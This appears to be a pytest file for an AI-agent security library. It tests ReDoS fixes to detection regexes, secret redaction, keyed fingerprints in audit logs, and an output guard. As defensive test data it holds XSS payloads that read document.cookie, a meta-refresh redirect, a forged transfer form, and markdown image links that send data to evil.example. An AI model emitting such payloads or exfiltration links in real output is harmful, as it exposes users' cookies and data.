"""Stage 3 ReDoS fixes: rules that were quadratic now scale linearly and match as before."""

import ast
import pathlib
import random
import re
import time
import warnings

import pytest

from agentsec import rules

_WS = r"[\t\n\f\r ]"
# The patterns before the fix, to check the new ones give the same matches.
OLD = {
    "refresh": (
        _WS
        + r"*[\d.]+(?![^\t\n\f\r ;,])"
        + _WS
        + r"*[;,]?"
        + _WS
        + r"*(?:url"
        + _WS
        + r"*="
        + _WS
        + r"""*)?(?:"([^"]*)|'([^']*)|(.+))""",
        re.IGNORECASE | re.DOTALL,
    ),
    "no_host": (r"(?:[a-z][a-z0-9+.-]*:)?[/\\]*", re.IGNORECASE),
    "fence_open": (r"( *)(`{3,}(?=[^`]*\Z)|~{3,})", 0),
    "table_rule": (r" {0,3}\|?(?:[ \t]*:?-+:?[ \t]*\|)+(?:[ \t]*:?-+:?[ \t]*)?", 0),
    "conversation_to_argument.en.arg_name": (
        r"""['"`]?([\w-]+)['"`]?\s(?:parameter|argument|param|arg|field|body|property)s?\b"""
        r"""|\bas\s['"`]([\w-]+)""",
        0,
    ),
}
# How each caller applies the rule: urls.py:164 match, exfil.py:89 fullmatch,
# markdown.py:364 match, markdown.py:347 fullmatch, mcp.py:338 finditer.
USE = {
    "refresh": ("match", "finditer"),
    "no_host": ("fullmatch",),
    "fence_open": ("match",),
    "table_rule": ("fullmatch",),
    "conversation_to_argument.en.arg_name": ("finditer",),
}
FILE = {"conversation_to_argument.en.arg_name": "mcp_poison"}
# The worst input found for each old pattern, as a function of its length.
WORST = {
    "refresh": [lambda n: (" \n\t" * n)[:n], lambda n: "1" * n],
    "no_host": [lambda n: "a" * n, lambda n: "a." * (n // 2)],
    "fence_open": [lambda n: " " * n, lambda n: ("``" + " " * 30) * (n // 32)],
    "table_rule": [lambda n: "-" * n, lambda n: ("|" + "-" * 20) * (n // 21), lambda n: " " * n],
    "conversation_to_argument.en.arg_name": [
        lambda n: "property" * (n // 8),
        lambda n: "\u4e2d\u6587\u65e5\u672c" * (n // 4),
        lambda n: "x argument-" * (n // 11),
    ],
}
# Characters each rule's syntax turns on, for random inputs.
ALPHABET = {
    "refresh": " \t\n;,=.1'\"urlURa",
    "no_host": "a1+.-:/\\Z ",
    "fence_open": " `~a\t",
    "table_rule": " \t|:-a",
    "conversation_to_argument.en.arg_name": " \t-_'\"`asargumentfieldbodypropyx\u4e2d",
}


def _new(rule_id):
    return rules.load("detection", FILE.get(rule_id, "validators")).compile(rule_id)


def _old(rule_id):
    pattern, flags = OLD[rule_id]
    return re.compile(pattern, flags)


def _result(p, how, s):
    if how == "finditer":
        return [(m.span(), m.groups()) for m in p.finditer(s)]
    m = getattr(p, how)(s)
    return m and (m.span(), m.groups())


def _corpus():
    """Every string constant up to 4 KB in the tests, and each of its lines."""
    out = set()
    for path in pathlib.Path(__file__).parent.glob("*.py"):
        try:
            with warnings.catch_warnings():
                warnings.simplefilter("ignore")  # escapes in other tests' sources
                tree = ast.parse(path.read_text(encoding="utf-8"))
        except (SyntaxError, UnicodeDecodeError):
            continue
        for node in ast.walk(tree):
            if isinstance(node, ast.Constant) and isinstance(node.value, str):
                if len(node.value) <= 4096:
                    out.add(node.value)
                    out.update(node.value.splitlines())
    return sorted(out)


@pytest.mark.parametrize("rule_id", sorted(OLD))
def test_same_matches_as_before(rule_id):
    old, new = _old(rule_id), _new(rule_id)
    rng = random.Random(rule_id)
    alphabet = ALPHABET[rule_id]
    texts = _corpus() + [
        "".join(rng.choice(alphabet) for _ in range(rng.randrange(40))) for _ in range(20_000)
    ]
    for how in USE[rule_id]:
        for s in texts:
            assert _result(new, how, s) == _result(old, how, s), (rule_id, how, s)


def test_hand_picked_cases_match_as_before():
    cases = {
        "refresh": ["5; url=https://e.x/", "  0;URL='a'", "1 x", '.5,"q"', "1   ", "x1;u"],
        "no_host": ["https:", "//", "https://", "a:", "1a:", "www.e.x:", "a.b-c+d:\\\\", "a"],
        "fence_open": ["```", "   ```py", "~~~~", "```a`", "    ````", " `` ``", "```  ``"],
        "table_rule": ["|---|:--:|", "---|---", " |-|", "    |-|", "|-|-", "|--- x|", "| - |"],
        "conversation_to_argument.en.arg_name": [
            "pass it in the 'context' argument",
            "x argument-y field",
            "as 'notes' and the body field",
            "the context_window parameters of it",
            "foo-bar param, as `baz`",
        ],
    }
    for rule_id, texts in cases.items():
        old, new = _old(rule_id), _new(rule_id)
        for s in texts:
            for how in ("match", "fullmatch", "finditer") if rule_id == "refresh" else USE[rule_id]:
                assert _result(new, how, s) == _result(old, how, s), (rule_id, how, s)


def _scan_time(p, text, times):
    start = time.thread_time()
    for _ in range(times):
        for _m in p.finditer(text):
            pass
    return (time.thread_time() - start) / times


def _reps(p, text):
    """Repeats of a scan that read at least ~50 ms on Windows' 15.6 ms CPU tick."""
    reps = 1
    while _scan_time(p, text, reps) * reps < 0.05 and reps < 4096:
        reps *= 2
    return reps


@pytest.mark.parametrize("rule_id", sorted(OLD))
def test_worst_input_scales_linearly(rule_id):
    # finditer tries every start, the strictest way to apply a rule. 8 KB against 128 KB:
    # linear is about 16x, quadratic 256x, and the 64x limit sits 4x from each (a 64 KB
    # probe's 24x limit was hit at 24x by a linear rule under -n auto load). Best of 3,
    # alternating so both see the same load.
    p = _new(rule_id)
    for make in WORST[rule_id]:
        small, large = make(8 * 1024), make(128 * 1024)
        n8, n128 = _reps(p, small), _reps(p, large)
        runs = [(_scan_time(p, small, n8), _scan_time(p, large, n128)) for _ in range(3)]
        t8, t128 = min(r[0] for r in runs), min(r[1] for r in runs)
        assert t128 < 64 * t8, (rule_id, t8, t128)
        assert t128 < 4.0, (rule_id, t128)


def _redact_time(text, times=1):
    from agentsec.middleware.redact import find_sensitive

    start = time.thread_time()
    for _ in range(times):
        find_sensitive(text, raw=True, include_email=True, escapes=True, max_scan_chars=len(text))
    return time.thread_time() - start


# G-M1: a value key in one long run reread the run per key; G-L4: "--name=" tried the
# credential names at 128 offsets.
@pytest.mark.parametrize("unit", ["value=", "Value=", "x.value=", "value:", "--name="])
def test_redact_value_first_and_name_flag_scale_linearly(unit):
    # One 200 KB scan against eight 25 KB scans, the same total text: linear is about 1x,
    # quadratic 8x. Alternating, best of 3 on thread CPU (each side is over Windows' tick).
    def make(n):
        return (unit * (n // len(unit) + 1))[:n]

    small, large = make(25_000), make(200_000)
    runs = [(_redact_time(small, 8), _redact_time(large)) for _ in range(3)]
    eight_small, one_large = min(r[0] for r in runs), min(r[1] for r in runs)
    assert one_large < 3 * eight_small, (unit, eight_small, one_large)
    assert one_large < 10.0, (unit, one_large)  # about 60 s (value=) and 8 s (--name=) before


def test_redact_value_first_pairs_still_redact():
    from agentsec.middleware.redact import find_sensitive

    for text, secret in (
        ("value=hunter2xyz name=password", "hunter2xyz"),
        ("value=s3cr3tT0k, Name=api_key", "s3cr3tT0k"),
        ("x.value=value=abcdef12 name=db_password", "value=abcdef12"),
        ("aws ssm put-parameter --name /prod/db/password --value Zq9xLm2w", "Zq9xLm2w"),
    ):
        spans = [text[f.start : f.end] for f in find_sensitive(text)]
        assert any(secret in s for s in spans), (text, spans)


# G-L1: the holdback's open-credential-element check, once a body regex tried at every opener.
_OLD_OPEN_ELEMENT = re.compile(
    r"<([\w.:-]{0,64}?(?i:pass|pwd|secret|token|key|credential|auth)[\w.:-]{0,64})"
    r"(?:[ \t][^<>\n]{0,256})?>(?:(?!</\1\s*>)[^<]|<(?!/\1\s*>))*+\Z"
)


def test_open_element_answers_as_before():
    from agentsec.gateway.holdback import _open_element

    rng = random.Random(11)
    parts = ["<pass>", "</pass>", "</pass \n>", "<Pass>", "</PASS>", "<token a=1>", "</token>"]
    parts += ["<api.key>", "</api.key>", "<passx>", "</passx>", "x", "\n", "<", "</", ">", " "]
    for _ in range(20_000):
        s = "".join(rng.choice(parts) for _ in range(rng.randrange(12)))
        assert _open_element(s) == bool(_OLD_OPEN_ELEMENT.search(s)), s


def test_open_value_scales_linearly_in_openers():
    from agentsec.gateway.holdback import _open_value

    def make(n):
        return "<pass>" * (n // 6) + "</pass>" + "The report is fine. " * 400

    def took(text, times):
        start = time.thread_time()
        for _ in range(times):
            _open_value(text)
        return (time.thread_time() - start) / times

    small, large = make(8 * 1024), make(64 * 1024)
    runs = [(took(small, 64), took(large, 8)) for _ in range(3)]
    t8, t64 = min(r[0] for r in runs), min(r[1] for r in runs)
    assert t64 < 3 * 8 * t8, (t8, t64)
    assert t64 < 2.0, t64


# G-L3: the custom-detector gate probes a run of each repeated group's unit and each example.
@pytest.mark.parametrize(
    ("pattern", "example"),
    [(r"\b(?:\d{3}-)+\d{4}\b", "123-456-7890"), (r"(?:ab)+(?:ab)+(?:ab)+!", "abababab!")],
)
def test_detector_gate_refuses_multi_character_blowups(pattern, example):
    from agentsec.middleware.dlp import DlpConfigError, DlpPolicy

    entry = {"kind": "acct", "category": "pii", "pattern": pattern, "examples": [example]}
    with pytest.raises(DlpConfigError, match="slow|takes over"):
        DlpPolicy.from_dict({"detectors": [entry]})


def test_detector_gate_keeps_a_linear_grouped_pattern():
    from agentsec.middleware.dlp import DlpPolicy

    entry = {
        "kind": "acct",
        "category": "pii",
        "pattern": r"\bACCT(?:-[0-9]{4}){3}\b",
        "examples": ["ACCT-1234-5678-9012"],
    }
    DlpPolicy.from_dict({"detectors": [entry]})


_GL6_KEY = b"k" * 32
_GL6_KEY2 = b"j" * 32


def _redact_hmac(key: bytes, value: str) -> str:
    """The documented formula, written out: HMAC-SHA256 under HMAC(key, label), 16 hex."""
    import hashlib
    import hmac

    derived = hmac.new(key, b"agentsec-redact-v1", hashlib.sha256).digest()
    return hmac.new(derived, value.encode(), hashlib.sha256).hexdigest()[:16]


def _plain_and_dlp(key: bytes, *values: str) -> set[str]:
    """What a fingerprint must never equal: a plain SHA-256 and the DLP match fingerprint."""
    import hashlib
    import hmac

    out = set()
    for value in values:
        out.add(hashlib.sha256(value.encode()).hexdigest()[:16])
        out.add(hmac.new(key, value.encode(), hashlib.sha256).hexdigest()[:16])
    return out


def _url_findings(key: bytes | None, canary: str):
    from agentsec.middleware.validators import (
        BlocklistLinkValidator,
        EgressAllowlistValidator,
        ExfilLinkValidator,
    )
    from agentsec.sandbox.blocklist import Blocklist

    text = f"![x](https://{canary}.evil.example/p.png) [l](https://{canary}.evil.example/)"
    blocklist = Blocklist.from_entries(domains=["evil.example"])
    found = ExfilLinkValidator(["ok.com"], fingerprint_key=key).check(text)
    found += EgressAllowlistValidator(["ok.com"], fingerprint_key=key).check(text)
    found += BlocklistLinkValidator(blocklist, fingerprint_key=key).check(text)
    assert len(found) >= 4 and {"external image URL", "external URL"} <= {v.message for v in found}
    assert "blocklisted URL" in {v.message for v in found}
    return found


# G-L6: violation messages reach the audit log, so they carry no host from the answer, and
# the detail only a keyed fingerprint of it (a plain hash of a domain is reversed from a list).
def test_url_violation_messages_hold_no_host():
    canary = "zx81canary4417q"
    host = f"{canary}.evil.example"
    for v in _url_findings(None, canary):
        assert canary not in v.message and canary not in str(v.detail), v
        # No key: no fingerprint at all, never a plain hash.
        assert not {"host_hmac", "host_sha256", "host"} & set(v.detail or {}), v
    bad = _plain_and_dlp(_GL6_KEY, host)
    found = _url_findings(_GL6_KEY, canary)
    for v in found:
        assert canary not in v.message and canary not in str(v.detail), v
        assert v.detail["host_hmac"] == _redact_hmac(_GL6_KEY, host), v
        assert not bad & set(map(str, v.detail.values())), v
    other = {v.detail["host_hmac"] for v in _url_findings(_GL6_KEY2, canary)}
    assert other.isdisjoint({v.detail["host_hmac"] for v in found})


def test_blocklist_hit_record_keys_the_url():
    from agentsec.middleware.validators import BlocklistLinkValidator
    from agentsec.sandbox.blocklist import Blocklist

    canary = "zx81canary4417q"
    url = f"https://evil.example/{canary}"

    def records(key: bytes | None) -> list[dict]:
        out: list[dict] = []
        blocklist = Blocklist.from_entries(domains=["evil.example"])
        assert BlocklistLinkValidator(blocklist, out.append, fingerprint_key=key).check(
            f"[l]({url})"
        )
        assert out and canary not in str(out), out
        return out

    for rec in records(None):  # no key: no URL fingerprint at all, never a plain hash
        assert not {"url_hmac", "url_sha256"} & set(rec), rec
    keyed = records(_GL6_KEY)
    assert all(r["url_hmac"] == _redact_hmac(_GL6_KEY, url) for r in keyed), keyed
    assert all(r["url_hmac"] not in _plain_and_dlp(_GL6_KEY, url) for r in keyed)
    assert {r["url_hmac"] for r in records(_GL6_KEY2)}.isdisjoint(r["url_hmac"] for r in keyed)


def test_redact_hmac_is_not_the_dlp_fingerprint():
    from agentsec.middleware.dlp import DlpPolicy

    fp = DlpPolicy(fingerprint_key=_GL6_KEY)._fingerprint("zx81canary4417q.evil.example")
    assert fp is not None and fp.split(":")[1] != _redact_hmac(
        _GL6_KEY, "zx81canary4417q.evil.example"
    )


def test_dlp_hash_purpose_redact_prints_the_detail_fingerprint(monkeypatch, capsys):
    import io
    import sys

    from agentsec.cli import main

    monkeypatch.setenv("GL6_KEY", _GL6_KEY.decode())
    monkeypatch.setattr(sys, "stdin", io.TextIOWrapper(io.BytesIO(b'"open"\n'), encoding="utf-8"))
    assert main(["dlp", "hash", "--key", "env:GL6_KEY", "--purpose", "redact"]) == 0
    assert capsys.readouterr().out.strip() == _redact_hmac(_GL6_KEY, '"open"')


# G-M2: Python-Markdown renders the HTML in a tilde fence, or in a backtick block with a
# blank line or an inner run in it (no fenced_code extension), so those are checked as text.
@pytest.mark.parametrize(
    "text",
    [
        "~~~\n<img src=x onerror=alert(document.cookie)>\n~~~\n",
        " ~~~\n <img src=x onerror=alert(document.cookie)>\n ~~~\n",
        "~~~\n<form action=/transfer method=post><button>Confirm</button></form>\n~~~\n",
        "~~~\n<meta http-equiv=refresh content='0;url=https://evil.example/'>\n~~~\n",
        "```\nx\n\n<img src=x onerror=alert(1)>\n```\n",
        "```\na ``` <img src=x onerror=alert(1)>\n```\n",
    ],
)
def test_fences_python_markdown_renders_are_checked(text):
    from agentsec.middleware.validators import OutputGuard

    r = OutputGuard.default().process(text)
    assert not r.allowed or r.text != text, (text, r.violations)


def test_column_zero_backtick_fence_stays_code():
    from agentsec.middleware.validators import OutputGuard

    text = "Example:\n\n```html\n<img src=x onerror=alert(1)>\n```\n"
    r = OutputGuard.default().process(text)
    assert r.allowed and r.text == text, r.violations


def test_tilde_image_is_an_image_not_a_link():
    from agentsec.middleware.validators import Action, OutputGuard

    text = "~~~\n![x](https://evil.example/?d=hello)\n~~~\n"
    r = OutputGuard.default(links_action=Action.WARN).process(text)
    assert not r.allowed or r.text != text, r.violations


_GL6_SCHEMA = {
    "type": "object",
    "required": ["action"],
    "additionalProperties": False,
    "properties": {
        "action": {"enum": ["open", "close"]},
        "note": {"type": "string", "maxLength": 4},
        "code": {"type": "string", "pattern": "^[a-z]*$"},
        "n": {"type": "integer"},
    },
}
_GL6_NEEDLE = "zx81plain4417q"


@pytest.mark.parametrize(
    ("doc", "keyword", "needle", "instance"),
    [
        ({"action": _GL6_NEEDLE}, "enum", _GL6_NEEDLE, _GL6_NEEDLE),
        ({"action": "open", "note": _GL6_NEEDLE}, "maxLength", _GL6_NEEDLE, _GL6_NEEDLE),
        (
            {"action": "open", "code": _GL6_NEEDLE.upper()},
            "pattern",
            _GL6_NEEDLE.upper(),
            _GL6_NEEDLE.upper(),
        ),
        ({"action": "open", "n": _GL6_NEEDLE}, "type", _GL6_NEEDLE, _GL6_NEEDLE),
        (
            {"action": "open", _GL6_NEEDLE: 1},
            "additionalProperties",
            _GL6_NEEDLE,
            {"action": "open", _GL6_NEEDLE: 1},
        ),
    ],
)
def test_json_schema_violation_withholds_output_values(doc, keyword, needle, instance):
    import json

    from agentsec.middleware.audit import AuditLogger, MemorySink
    from agentsec.middleware.pipeline import AgentMiddleware
    from agentsec.middleware.validators import JsonSchemaValidator, OutputGuard

    text = json.dumps(doc)
    [v] = JsonSchemaValidator(_GL6_SCHEMA).check(text)
    assert needle not in v.message and needle not in json.dumps(v.detail), v
    assert keyword in v.message, v.message
    assert v.detail == {"keyword": keyword}, v  # no key: no fingerprint, never a plain hash

    [v1] = JsonSchemaValidator(_GL6_SCHEMA, fingerprint_key=_GL6_KEY).check(text)
    [v1b] = JsonSchemaValidator(_GL6_SCHEMA, fingerprint_key=_GL6_KEY).check(text)
    [v2] = JsonSchemaValidator(_GL6_SCHEMA, fingerprint_key=_GL6_KEY2).check(text)
    assert needle not in v1.message and needle not in json.dumps(v1.detail), v1
    mac = v1.detail["value_hmac"]
    assert v1.detail["keyword"] == keyword and re.fullmatch("[0-9a-f]{16}", mac)
    assert mac == v1b.detail["value_hmac"] != v2.detail["value_hmac"]
    serialised = json.dumps(instance, sort_keys=True, ensure_ascii=False)
    assert mac == _redact_hmac(_GL6_KEY, serialised)
    assert mac not in _plain_and_dlp(_GL6_KEY, needle, serialised)

    validator = JsonSchemaValidator(_GL6_SCHEMA, fingerprint_key=_GL6_KEY)
    sink = MemorySink()
    mw = AgentMiddleware(output_guard=OutputGuard([validator]), audit=AuditLogger(sink))
    r = mw.screen_output(text)
    assert not r.allowed
    dumped = json.dumps(sink.records)
    assert "validation" in dumped and keyword in dumped
    assert needle not in dumped, dumped
